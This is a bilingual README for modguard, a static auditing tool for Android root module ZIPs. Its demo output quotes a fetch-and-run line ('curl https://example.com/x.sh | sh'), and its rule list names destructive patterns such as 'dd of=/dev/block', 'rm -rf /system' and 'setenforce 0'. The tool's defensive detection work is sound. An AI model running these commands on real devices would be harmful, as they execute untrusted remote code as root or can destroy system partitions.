# modguard

**Audit a root module ZIP *before* you flash it.** / **刷模块之前，先审一遍。**

Magisk / KernelSU / APatch modules run as root from early boot. The usual
safety net — bootloop protectors — only kicks in *after* your phone stops
booting. modguard is the missing step before that: a static, read-only audit
of the module ZIP on your computer. Nothing is extracted, nothing is
executed, so it is safe to run on a module you do not trust yet.

Magisk / KernelSU / APatch 模块开机早期就以 root 运行。常见的防救砖模块
（bootloop protector）要等手机开不了机才生效。modguard 补的是刷机前那一步：
在电脑上静态审计模块 ZIP，只读、不解压、不执行，拿来查不信任的模块也安全。

## Install / 安装

```bash
pip install git+https://github.com/Likjjau/modguard.git
# or: pipx install git+https://github.com/Likjjau/modguard.git
# from source / 源码:
git clone https://github.com/Likjjau/modguard && cd modguard
pip install .
```

Pure Python ≥ 3.9, zero dependencies. / 纯 Python ≥ 3.9，零依赖。

## Usage / 用法

```bash
modguard suspicious-module.zip
modguard a.zip b.zip c.zip          # + cross-module conflict check
modguard --json module.zip          # machine-readable
modguard --md report.md module.zip  # Markdown report
modguard --fail-on high module.zip  # CI gate: exit 1 on high+
```

Example / 示例（`python examples/make_demo.py demo` 生成演示包）:

```
Sketchy Demo  [sketchy_demo v1.0]
  score 27/100  grade F  worst critical  files 4  overlay 1  binaries 0
  ✖ CRITICAL remote-code-exec customize.sh:2
      downloads and immediately executes remote code (curl|sh)
      | curl https://example.com/x.sh | sh
  ◆ HIGH     selinux-permissive customize.sh:3
      switches SELinux to permissive (setenforce 0)
  ...
```

## What it checks / 查什么

- **Structure / 结构** — `module.prop` present at ZIP root (not wrapped in a
  folder), id matches `^[a-zA-Z][a-zA-Z0-9._-]+$`, integer `versionCode`,
  LF line endings, `updateJson` not over plain HTTP.
- **ZIP safety / 压缩包安全** — zip-slip (`../`) entries, symlinks,
  duplicate entries, encrypted entries, zip-bomb compression ratios.
- **Shell scripts / 脚本** — 20+ rules over `customize.sh`,
  `post-fs-data.sh`, `service.sh`, …: `curl|sh`, `dd of=/dev/block/…`,
  partition formatting, `rm -rf /system`, `setenforce 0`, system remount-rw,
  setuid bits, `chmod 777`, `insmod`, persistent/read-only prop rewrites,
  `pm disable`, busy loops, long sleeps blocking early boot, hardcoded
  module paths. Comment lines are ignored.
- **Properties & SELinux / 属性与 SELinux** — sensitive `system.prop` keys
  (`ro.debuggable=1`, `ro.adb.secure=0`, …), permissive domains and
  wildcard `allow` rules in `sepolicy.rule`.
- **Binaries / 二进制** — ELF architecture inventory; a `zygisk/arm64-v8a.so`
  that is actually x86_64 (crashes zygote) is flagged; `.so` files that are
  not ELF at all.
- **Overlay risk / 覆盖风险** — `.replace` directory markers, privileged
  system apps, framework JAR overlays.
- **Conflicts / 模块冲突** — pass several ZIPs: duplicate module ids,
  two modules overlaying the same path, `system.prop` value clashes.

Each archive gets a 0–100 score and A–F grade. Findings carry file, line
number and the offending excerpt. Exit code is 1 when a finding reaches
`--fail-on` (default `critical`), 2 for a missing file — handy in CI for
module authors, and as a pre-flash habit for everyone else.

每个包给 0–100 分和 A–F 等级，问题带文件、行号和原文摘录。达到
`--fail-on` 等级时退出码为 1（默认 critical），适合模块作者放进 CI，
也适合刷机前随手查一下。

## Honest limits / 说清楚的局限

Static pattern matching is a smoke alarm, not a proof of safety. Obfuscated
scripts, encoded payloads and closed binaries can hide behaviour modguard
cannot see, and some flagged patterns are legitimate in well-known modules.
A clean report means "no obvious red flags", not "safe". Still only flash
modules from sources you trust, and keep a recovery path.

静态匹配是烟雾报警器，不是安全证明。混淆脚本、编码载荷、闭源二进制能藏住
它看不见的行为，有些被标记的写法在知名模块里也是合理的。报告干净只代表
“没明显红旗”，不代表安全。仍然只刷可信来源，并留好救砖手段。

## Development / 开发

```bash
python -m pytest -q     # 13 tests
python examples/make_demo.py demo && PYTHONPATH=src python -m modguard.cli demo/*.zip
```

MIT © Lik
